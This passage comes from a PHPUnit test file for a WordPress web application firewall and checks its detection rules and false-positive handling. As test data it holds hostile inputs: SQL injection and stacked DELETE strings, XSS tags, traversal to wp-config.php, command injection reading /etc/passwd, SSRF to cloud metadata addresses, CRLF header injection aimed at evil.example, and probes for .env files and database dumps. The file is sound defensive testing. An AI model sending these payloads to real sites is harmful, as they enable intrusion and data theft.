        self::assertFalse($result['body_truncated']);
    }

    public function testBodySurfaceRuleRequiresRequestBodyHydration(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-BODY',
                'name' => 'Body',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['body'],
                'patterns' => ['~alpha~'],
                'score' => 1,
                'action' => 'log',
            ],
        ]);

        self::assertTrue($waf->needsRequestBody());
        self::assertTrue($waf->needsRequestBody('POST'));
        self::assertFalse($waf->needsRequestBody('GET'));
        self::assertFalse($waf->needsRequestBody('GET', ['CONTENT_LENGTH' => '0']));
        self::assertTrue($waf->needsRequestBody('GET', ['CONTENT_LENGTH' => '12']));
        self::assertTrue($waf->needsRequestBody('OPTIONS', ['HTTP_TRANSFER_ENCODING' => 'chunked']));
        self::assertFalse($waf->needsRequestBody('HEAD'));
        self::assertFalse($waf->needsRequestBody('OPTIONS'));
    }

    public function testGetRequestWithoutEntityBodySkipsBodyHydrationEvenWhenBodyRulesExist(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-BODY-GET',
                'name' => 'Body GET',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['body'],
                'patterns' => ['~alpha~'],
                'score' => 1,
                'action' => 'log',
            ],
        ]);
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/search',
                'QUERY_STRING' => '',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'GET',
                'REMOTE_ADDR' => '203.0.113.10',
                'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
            ];
            $_POST = [
                'payload' => 'alpha',
            ];

            $request = MinimalWaf::requestFromGlobals(new WafSettings(), $waf->needsRequestBody('GET'));
            $result = $waf->evaluate($request);
        } finally {
            $_SERVER = $server;
            $_POST = [];
        }

        self::assertSame('', $request['body']);
        self::assertSame([], $request['body_sources']);
        self::assertFalse($result['matched']);
    }

    public function testTruncatedApplicationBodyBlocksInEnforcingModesAndLogsByDefault(): void
    {
        $request = [
            'uri' => '/wp-json/custom/v1/import',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/json',
            'body' => str_repeat('A', WafSettings::MIN_MAX_BODY_INSPECTION_BYTES + 128),
            'body_truncated' => true,
            'body_sources' => ['raw_body'],
        ];

        foreach (['enforce' => 'block', 'temporary' => 'block', 'log_only' => 'log'] as $mode => $expectedAction) {
            $waf = new MinimalWaf(null, new WafSettings([
                'mode' => $mode,
                'max_body_inspection_bytes' => WafSettings::MIN_MAX_BODY_INSPECTION_BYTES,
            ]));
            $result = $waf->evaluate($request);

            self::assertTrue($result['matched']);
            self::assertTrue($result['body_truncated']);
            self::assertSame($expectedAction, $result['action']);
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $result['blocking_rules']);
            self::assertNotContains(MinimalWaf::TRUNCATED_BODY_RULE, $result['challenge_rules']);
        }
    }

    public function testRawBodyTruncationAcrossContentTypes(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach (['text/plain', 'application/octet-stream', ''] as $type) {
            $request = [
                'method' => 'POST',
                'uri' => '/wp-json/example/v1/import',
                'user_agent' => 'Mozilla',
                'content_type' => $type,
                'body' => 'ordinary input',
                'body_sources' => ['raw_body'],
            ];
            self::assertNotContains(MinimalWaf::TRUNCATED_BODY_RULE, $waf->evaluate($request)['rules']);
            $request['body_truncated'] = true;
            $result = $waf->evaluate($request);
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $result['blocking_rules']);
            self::assertSame('block', $result['action']);
        }
    }

    public function testEachBodyRepresentationRetainsItsInspectionBudget(): void
    {
        $limit = WafSettings::DEFAULT_MAX_BODY_INSPECTION_BYTES;
        $request = [
            'uri' => '/wp-json/example/v1/save',
            'method' => 'POST',
            'user_agent' => 'Mozilla',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'notes=' . str_repeat('a', $limit - 100) . '&tag=hello%20world',
        ];
        $settings = new WafSettings(['mode' => 'enforce']);

        foreach (['body', 'all'] as $field) {
            $waf = new MinimalWaf([[
                'id' => 'fixture-normalized-body',
                'fields' => [$field],
                'patterns' => ['~tag=hello world~'],
            ]], $settings);
            $result = $waf->evaluate($request);

            self::assertSame('block', $result['action'], $field);
            self::assertSame(['fixture-normalized-body'], $result['rules']);
            self::assertFalse($result['body_truncated']);
            self::assertFalse($result['budget_exhausted']);
        }

        $result = (new MinimalWaf(null, $settings))->evaluate($request);
        self::assertSame([], $result['rules'], (string) json_encode($result['pcre_errors']));
        self::assertFalse($result['budget_exhausted']);
    }

    public function testInspectionSurfacesBuildHeaderNamesAndValues(): void
    {
        $surfaces = MinimalWaf::inspectionSurfaces([
            'headers' => [
                'X-Test-Header' => 'alpha',
                'X-Second' => 'beta',
            ],
        ], 1024, ['headers', 'header_values']);

        self::assertStringContainsString('x-test-header: alpha', $surfaces['headers']);
        self::assertStringContainsString('x-second: beta', $surfaces['headers']);
        self::assertStringContainsString('alpha', $surfaces['header_values']);
        self::assertStringContainsString('beta', $surfaces['header_values']);
        self::assertStringNotContainsString('x-test-header:', $surfaces['header_values']);
    }

    public function testDefaultRulesDoNotBuildRedundantAllSurface(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/uploads/?C=N;O=D',
            'query_string' => 'C=N;O=D',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
            'headers' => [],
            'body' => '',
            'body_truncated' => false,
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('uri', $result['inspected_surfaces']);
        self::assertNotContains('all', $result['inspected_surfaces']);
    }

    public function testParsedCommentBodyXssIsInspected(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'bodyFromInput');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        $_POST = [
            'author' => 'Reader',
            'comment' => '<script>alert(1)</script>',
            '_wpnonce' => 'nonce-value',
        ];

        $body = $method->invoke(null, [
            'REQUEST_METHOD' => 'POST',
            'REQUEST_URI' => '/wp-comments-post.php',
            'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
        ], new WafSettings());

        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-comments-post.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => (string) $body['body'],
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-003', $result['rules']);
        self::assertStringNotContainsString('nonce-value', (string) json_encode($result));
    }

    public function testEnforceModeBlocksDefaultRuleAction(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('enforce', $result['mode']);
        self::assertSame('block', $result['action']);
        self::assertContains('SX-WAF-CRS-001', $result['blocking_rules']);
    }

    public function testTemporaryModeBlocksDefaultRuleAction(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'temporary',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('temporary', $result['mode']);
        self::assertSame('block', $result['action']);
        self::assertContains('SX-WAF-CRS-001', $result['blocking_rules']);
    }

    public function testUnsupportedLearningModeFallsBackToLogOnly(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'learning',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('log_only', $result['mode']);
        self::assertSame('log', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SX-WAF-CRS-001', $result['blocking_rules']);
    }

    public function testRuleLogActionPreventsEnforcedBlock(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
            'rule_actions' => [
                'SX-WAF-CRS-001' => 'log',
            ],
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('log', $result['action']);
        self::assertFalse($result['would_block']);
        self::assertSame([], $result['blocking_rules']);
        self::assertSame('log', $result['rule_details'][0]['action']);
    }

    public function testEnforceModeChallengesChallengeRuleAction(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
            'rule_actions' => [
                'SX-WAF-CRS-001' => 'challenge',
            ],
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('challenge', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SX-WAF-CRS-001', $result['blocking_rules']);
        self::assertContains('SX-WAF-CRS-001', $result['challenge_rules']);
        self::assertSame('challenge', $result['rule_details'][0]['action']);
    }

    public function testDoubleEncodedSqlInjectionRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/search/',
            'query_string' => 'q=%2527%2520OR%25201%253D1',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-001', $result['rules']);
    }

    public function testSqlCommentObfuscatedUnionRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/search/',
            'query_string' => 'id=1%20UNION/**/SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-001', $result['rules']);
    }

    public function testSqlCommentRuleDoesNotMatchStandaloneHashText(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/search/',
            'query_string' => 'q=I love C#',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertNotContains('SX-WAF-CRS-001', $result['rules']);
    }

    public function testXssRequestMatchesAfterDecoding(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/?q=%253Cscript%253Ealert(1)%253C/script%253E',
            'query_string' => 'q=%253Cscript%253Ealert(1)%253C/script%253E',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-003', $result['rules']);
    }

    public function testPlainAlertTextDoesNotTriggerXssRule(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/search/',
            'query_string' => 'q=please call alert(1) when the build is done',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertNotContains('SX-WAF-CRS-003', $result['rules']);
    }

    public function testInlineEventHandlerChallengesInsteadOfBlocksByDefault(): void
    {
        $result = (new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ])))->evaluate([
            'uri' => '/preview/',
            'query_string' => 'html=<div onclick=doThing>Preview</div>',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('challenge', $result['action']);
        self::assertContains('SX-WAF-CRS-003A', $result['rules']);
        self::assertContains('SX-WAF-CRS-003A', $result['challenge_rules']);
        self::assertNotContains('SX-WAF-CRS-003', $result['blocking_rules']);
    }

    public function testTraversalRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/uploads/../../wp-config.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-002', $result['rules']);
    }

    public function testCommandInjectionRequestMatchesBody(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-admin/admin-ajax.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'action=test&payload=ok; cat /etc/passwd',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-004', $result['rules']);
    }

    public function testCommandInjectionRuleIgnoresNormalBrowserHeaders(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/',
            'query_string' => '',
            'user_agent' => 'Mozilla/5.0 Chrome/149.0 Safari/537.36',
            'method' => 'GET',
            'headers' => [
                'cookie' => 'wordpress_logged_in=abc; wp-settings-time-1=1782197202',
                'sec-ch-ua' => '"Chromium";v="149", "Not=A?Brand";v="24"',
                'referer' => 'https://example.test/wp-admin/admin.php?page=shield-x-activity',
            ],
        ]);

        self::assertNotContains('SX-WAF-CRS-004', $result['rules']);
    }

    public function testMultipartBinaryBodyContentIsNotInspected(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-admin/async-upload.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'multipart/form-data; boundary=test',
            'body' => 'payload=ok; cat /etc/passwd',
        ]);

        self::assertFalse($result['matched']);
    }

    public function testSsrfRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/proxy/',
            'query_string' => 'url=http://169.254.169.254/latest/meta-data/',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-005', $result['rules']);
    }

    public function testPrivateUrlFetchTargetMatchesSsrfRule(): void
    {
        $queryResult = (new MinimalWaf())->evaluate([
            'uri' => '/proxy/',
            'query_string' => 'url=http://127.0.0.1:8080/admin',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        $jsonResult = (new MinimalWaf())->evaluate([
            'uri' => '/api/fetch',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/json',
            'body' => '{"target":"http://192.168.1.10/status"}',
        ]);

        self::assertTrue($queryResult['matched']);
        self::assertContains('SX-WAF-CRS-005', $queryResult['rules']);
        self::assertTrue($jsonResult['matched']);
        self::assertContains('SX-WAF-CRS-005', $jsonResult['rules']);
    }

    public function testLocalSiteUrlValueDoesNotMatchSsrfRule(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/?wckm-api=activate_key',
            'query_string' => 'wckm-api=activate_key',
            'user_agent' => 'WordPress/6.8; http://localhost:8080',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'key=****-LP23&instance=http%3A%2F%2Flocalhost%3A8080',
        ]);

        self::assertFalse($result['matched']);
    }

    public function testHeaderInjectionRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
            'headers' => [
                'x-test' => "safe\r\nX-Injected: yes",
            ],
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-006', $result['rules']);
    }

    /**
     * @param array<string,mixed> $extra
     * @return array<int,string>
     */
    private function enforcedRules(string $uri, string $body = '', array $headers = [], array $extra = []): array
    {
        return array_values((new MinimalWaf(null, new WafSettings(['mode' => 'enforce'])))->evaluate($extra + [
            'uri' => $uri,
            'path' => (string) parse_url($uri, PHP_URL_PATH),
            'query_string' => (string) parse_url($uri, PHP_URL_QUERY),
            'user_agent' => 'Mozilla/5.0',
            'method' => $body === '' ? 'GET' : 'POST',
            'headers' => $headers,
            'body' => $body,
            'body_is_inspection_text' => $body !== '',
            'content_type' => 'application/x-www-form-urlencoded',
        ])['rules']);
    }

    /** Issue 1240: ordinary messages, searches and links must not be blocked. */
    public function testOrdinaryMessagesAndLinksDoNotMatchSqlHeaderOrFileRules(): void
    {
        foreach ([
            'How do I delete a photo from my album?', 'What can I delete from Facebook', 'Please update my address, I am all set',
            'I ran the update and now I am all set, thanks', 'How do I insert an image into my post (the new editor)?',
            'Please drop me a line about the table', 'We drop the table off at noon', 'Can you delete my account from the site; thanks',
            'Please update the page. The date is set: June = busy', 'Delete the old menu from the site where it says Home',
            "Hello\r\nPhone: 0123", "Event\r\nLocation: Room 5\r\nDate: 5 June\r\nHost: Anna\r\nStatus: open",
            "Hi\nX-ray: fine", "Dear team\nSubject: hello\nFrom: Bob", "Hi\nE-mail: a@b.c",
        ] as $message) {
            self::assertSame([], $this->enforcedRules('/contact/', http_build_query(['m' => $message, 'email' => 'a@example.com'])), $message);
            self::assertSame([], $this->enforcedRules('/contact/', 'm=' . $message), $message);
            if (strpos($message, "\n") === false) {
                self::assertSame([], $this->enforcedRules('/?s=' . urlencode($message)), $message);
            }
        }
        foreach (['/?utm_source=market.envato.com', '/?ref=www.environment.gov.au', '/?s=learn.sql', '/?s=learn+.sql+basics', '/?ref=www.sqlservercentral.com', '/?u=site.environment'] as $uri) {
            self::assertSame([], $this->enforcedRules($uri), $uri);
        }
    }

    /** Issue 1240: every real statement, header and file probe is still recognised. */
    public function testSqlHeaderAndFileAttacksAreStillRecognized(): void
    {
        foreach ([
            "1'; insert into wp_users (user_login,user_pass) values ('a','b')", 'insert into users values(1,2)', 'INSERT/**/INTO/**/wp_users/**/(a)/**/VALUES(1)',
            'insert ignore into `t` set a=1', 'insert into t(a) select b from c', "1; update wp_users set user_pass='x'", 'update`users`set`pass`=1',
            'update wp_options o set o.option_value=1 where 1', 'update/**/users/**/set/**/a=1', "update users\nset a=1", 'update a join b on a.id=b.id set a.x=1',
            'update t1, t2 set t1.a=t2.b', 'delete from wp_users', 'delete from users where id=1', 'delete from users;', "'; delete from users",
            'delete t1 from t1 inner join t2 on t1.id=t2.id where t2.x is null', 'delete/**/from/**/users/**/where/**/id>0', '1);drop table wp_users',
            'drop table users', 'drop table if exists `x`', 'delete from users order by id limit 1', "update public.users set name = 'x'", 'update [users] set [a]=1',
        ] as $attack) {
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/?id=' . rawurlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/?id=' . urlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', 'id=' . urlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', 'id=' . $attack), $attack);
        }
        foreach ([
            "\r\nX-Injected: yes", "\r\nSet-Cookie: a=b", "\nLocation: https://evil.example/", "\r\nLocation: //evil", "\r\nContent-Type: text/html", "\r\nContent-Length: 0",
            "\nBcc: a@evil.example", "\nCc: <a@evil.example>", "\r\nAccess-Control-Allow-Origin: *", "\r\nHost: evil.example", "\r\nTransfer-Encoding: chunked", "\r\nStatus: 200 OK",
        ] as $attack) {
            self::assertContains('SX-WAF-CRS-006', $this->enforcedRules('/?q=' . rawurlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-006', $this->enforcedRules('/x', 'q=' . urlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-006', $this->enforcedRules('/', '', ['x-test' => 'a' . $attack]), $attack);
        }
        self::assertContains('SX-WAF-CRS-006', $this->enforcedRules('/', '', ['x-test' => "a\r\nFoo: bar"]));
        foreach ([
            '/.env', '/.env.bak', '/.env_old', '/.envrc', '/app/.env?x=1', '/dump.sql', '/dump.sql.gz', '/backup.zip', '/db.sqlite3', '/dump.sql~', '/wp-content/debug.log',
            '/?file=wp-config.php.bak', '/?file=dump.sql', '/?s=../dump.sql', '/?s=x&file=dump.sql', '/?file=a%2Esql&s=x', '/%2eenv', '/?s=.env', '/DUMP.SQL',
        ] as $uri) {
            self::assertContains('SX-WAF-WP-002', $this->enforcedRules($uri), $uri);
        }
    }

    /** Issue 1240: a database dump is recognised with any suffix; only the host of a web address is ignored. */
    public function testDatabaseDumpProbesAreRecognizedWithAnySuffix(): void
    {
        foreach ([
            '/dump.sql.', '/dump.sql.br', '/dump.sql.lzma', '/dump.sql.z', '/dump.sql.log', '/dump.sql.daily', '/dump.sqlite3', '/db.sql_old', '//dump.sql',
            '/dl.php?file=dump.sql.br', '/dl.php?file=//dump.sql', '/dl.php?file=https://e.example/dump.sql.br', '/dl.php?file=https%3A%2F%2Fe.example%2Fdump.sql',
            '/dl.php?file=phar://dump.sql.gz/x', '/?s=../dump.sql.br', '/backup.gzip', '/backup.tarball', '/debug.logs', '/a.envs',
        ] as $uri) {
            self::assertContains('SX-WAF-WP-002', $this->enforcedRules($uri), $uri);
        }
        foreach ([
            '/?u=https://foo.sql.com/x', '/?u=https%3A%2F%2Ffoo.sql.com%2Fx', '/?u=//foo.sql.com/x', '/?u=%2F%2Ffoo.sql.com%2Fx',
            '/?ref=www.sqlservercentral.com', '/?ref=www.sqlservercentral.com&page=2', '/?s=dump.sql',
        ] as $uri) {
            self::assertNotContains('SX-WAF-WP-002', $this->enforcedRules($uri), $uri);
        }
    }

    /** Issue 1240: a line break followed by any header name is an attack in an address, but ordinary text in a message. */
    public function testAnyInjectedHeaderNameIsRecognizedInTheQueryString(): void
    {
        foreach (['To: a@b.c', 'From: a@b.c', 'Subject: x', 'Location: evil.example', 'Injected: 1', 'Host: localhost'] as $header) {
            foreach (["\r\n", "\n"] as $break) {
                self::assertContains('SX-WAF-CRS-006', $this->enforcedRules('/?x=a' . rawurlencode($break . $header)), $header);
                self::assertNotContains('SX-WAF-CRS-006', $this->enforcedRules('/contact/', 'x=a' . rawurlencode($break . $header)), $header);
            }
        }
        self::assertSame([], $this->enforcedRules('/?x=' . rawurlencode("first line\r\nsecond line")));
    }

    /** Issue 1240: a DELETE after a semicolon is recognised whatever comes before it and whatever the table is called. */
    public function testStackedDeleteIsRecognizedAfterAnyText(): void
    {
        foreach ([
            'id desc;delete from users', '1 or true;delete from users', "id desc;\xc2\xa0delete from users", 'id desc; delete from users where true',
            'id desc;delete a from users a', 'id desc;delete u from users as u join b', "1; #x\ndelete from users", '1;delete/**/from/**/users',
            'foo;delete top(1) from users', 'foo;delete from users returning 1', '1;/*!delete from users*/', "delete from users where name like 'a%'",
            'delete from users where name like concat(a,b)', 'delete from users where id between 1 and 9', 'delete from users where exists(select 1)',
        ] as $attack) {
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/?id=' . rawurlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', 'id=' . rawurlencode($attack)), $attack);
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', (string) json_encode(['id' => $attack]), [], ['content_type' => 'application/json']), $attack);
        }
    }

    /** Issue 1240: more ordinary sentences with the words delete, from, where and like. */
    public function testOrdinaryDeleteRequestsWithWhereAndLikeAreAllowed(): void
    {
        foreach ([
            'Can you delete the picture from Facebook where I look like a clown?', 'Please delete the photo from album where people like me appear',
            'Please remove item 1234; delete my card from your system', 'Hi 15; delete the photo from my album', 'Remove 3; delete John from team',
            'Delete it from the page where no contact exists', 'delete the visit from June where I was between jobs',
        ] as $message) {
            self::assertSame([], $this->enforcedRules('/?m=' . rawurlencode($message)), $message);
            self::assertSame([], $this->enforcedRules('/contact/', 'm=' . rawurlencode($message)), $message);
            self::assertSame([], $this->enforcedRules('/contact/', (string) json_encode(['m' => $message]), [], ['content_type' => 'application/json']), $message);
        }
    }

    /** Issue 1240: an editor filters posts by author every day; an anonymous probe is still an attack. */
    public function testAuthorProbeRuleIgnoresOnlySignedInEditors(): void
    {
        $probes = ['/?author=1', '/wp-json/wp/v2/users'];
        foreach (array_merge($probes, ['/wp-admin/install.php']) as $uri) {
            self::assertContains('SX-WAF-WP-003', $this->enforcedRules($uri), $uri);
        }
        foreach ($probes as $uri) {
            self::assertNotContains('SX-WAF-WP-003', $this->enforcedRules($uri, '', [], ['signed_in_editor' => true]), $uri);
        }
        self::assertContains('SX-WAF-WP-003', $this->enforcedRules('/wp-admin/install.php', '', [], ['signed_in_editor' => true]));

        $server = $_SERVER;
        $keys = ['shieldx_test_current_user_id', 'shieldx_test_current_user_can', 'shieldx_test_is_user_logged_in'];
        $previous = array_intersect_key($GLOBALS, array_flip($keys));
        try {
            $_SERVER = ['REQUEST_URI' => '/?author=1', 'QUERY_STRING' => 'author=1', 'REQUEST_METHOD' => 'GET', 'HTTP_USER_AGENT' => 'Mozilla'];
            foreach ([[42, ['edit_posts' => true], false], [42, ['read' => true], true], [0, ['edit_posts' => true], true]] as [$user, $capabilities, $matches]) {
                unset($GLOBALS['shieldx_test_is_user_logged_in']);
                $GLOBALS['shieldx_test_current_user_id'] = $user;
                $GLOBALS['shieldx_test_current_user_can'] = $capabilities;
                $rules = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce'])))->evaluate(MinimalWaf::requestFromGlobals())['rules'];
                self::assertSame($matches, in_array('SX-WAF-WP-003', $rules, true));
            }
        } finally {
            $_SERVER = $server;
            foreach ($keys as $key) {
                unset($GLOBALS[$key]);
            }
            foreach ($previous as $key => $value) {
                $GLOBALS[$key] = $value;
            }
        }
    }

    public function testNormalWordPressAdminHeadersDoNotMatch(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/index.php?rest_route=%2Fwp%2Fv2%2Fusers%2Fme&context=edit&_locale=user',
            'query_string' => 'rest_route=%2Fwp%2Fv2%2Fusers%2Fme&context=edit&_locale=user',
            'user_agent' => 'Mozilla/5.0 Chrome/149.0.0.0 Safari/537.36',
            'method' => 'GET',
            'headers' => [
                'referer' => 'http://localhost:8080/wp-admin/admin.php?page=shield-x&shieldx_saved=1',
                'sec-ch-ua' => '"Chromium";v="149", "Not=A?Brand";v="8"',
                'cookie' => 'wordpress_test_cookie=WP Cookie check; wp-settings-1=libraryContent%3Dbrowse',
            ],
        ]);

        self::assertFalse($result['matched']);
    }

    public function testDangerousMethodMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'TRACE',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-007', $result['rules']);
    }

    public function testTemplateInjectionMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/search/',
            'query_string' => 'q={{7*7}}',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-008', $result['rules']);
    }

    public function testPrototypePollutionMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-json/custom/v1/save',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/json',
            'body' => '{"__proto__":{"polluted":true}}',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-009', $result['rules']);
    }

    public function testEvaluationBudgetStopsExcessiveRuleCatalogWork(): void
    {
        $patterns = [];
        for ($i = 0; $i < 700; $i++) {
            $patterns[] = '~never-match-' . (string) $i . '~';
        }

        $waf = new MinimalWaf([[
            'id' => 'SX-WAF-TEST-BUDGET',
            'name' => 'Budget Test',
            'category' => 'test',
            'severity' => 'low',
            'fields' => ['query_string'],
            'patterns' => $patterns,
            'score' => 1,
        ]]);

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => 'safe=true',
            'user_agent' => 'PHPUnit',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertTrue($result['budget_exhausted']);
        self::assertSame('log', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['rules']);
        self::assertNotContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['blocking_rules']);
        self::assertLessThanOrEqual(512, $result['pattern_evaluations']);
    }

    public function testRegexBacktrackingIsBounded(): void
    {
        $waf = new MinimalWaf([[
            'id' => 'SX-WAF-TEST-REDOS',
            'name' => 'Backtracking Test',
            'category' => 'test',
            'severity' => 'low',
            'fields' => ['query_string'],
            'patterns' => ['~^(a+)+$~'],
            'score' => 1,
        ]]);

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => str_repeat('a', 8000) . '!',
            'user_agent' => 'PHPUnit',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertTrue($result['would_block']);
        self::assertContains('SHIELDX-WAF-PCRE-ERROR', $result['rules']);
        self::assertNotEmpty($result['pcre_errors']);
        self::assertLessThan(250, (float) $result['analysis_time_ms']);
    }

    public function testScannerUserAgentMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/',
            'query_string' => '',
            'user_agent' => 'WPScan v3.8.25',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-001', $result['rules']);
    }

    public function testSensitiveWordPressFileProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-config.php.bak',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-002', $result['rules']);
    }

    public function testWordPressEnumerationProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-json/wp/v2/users',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

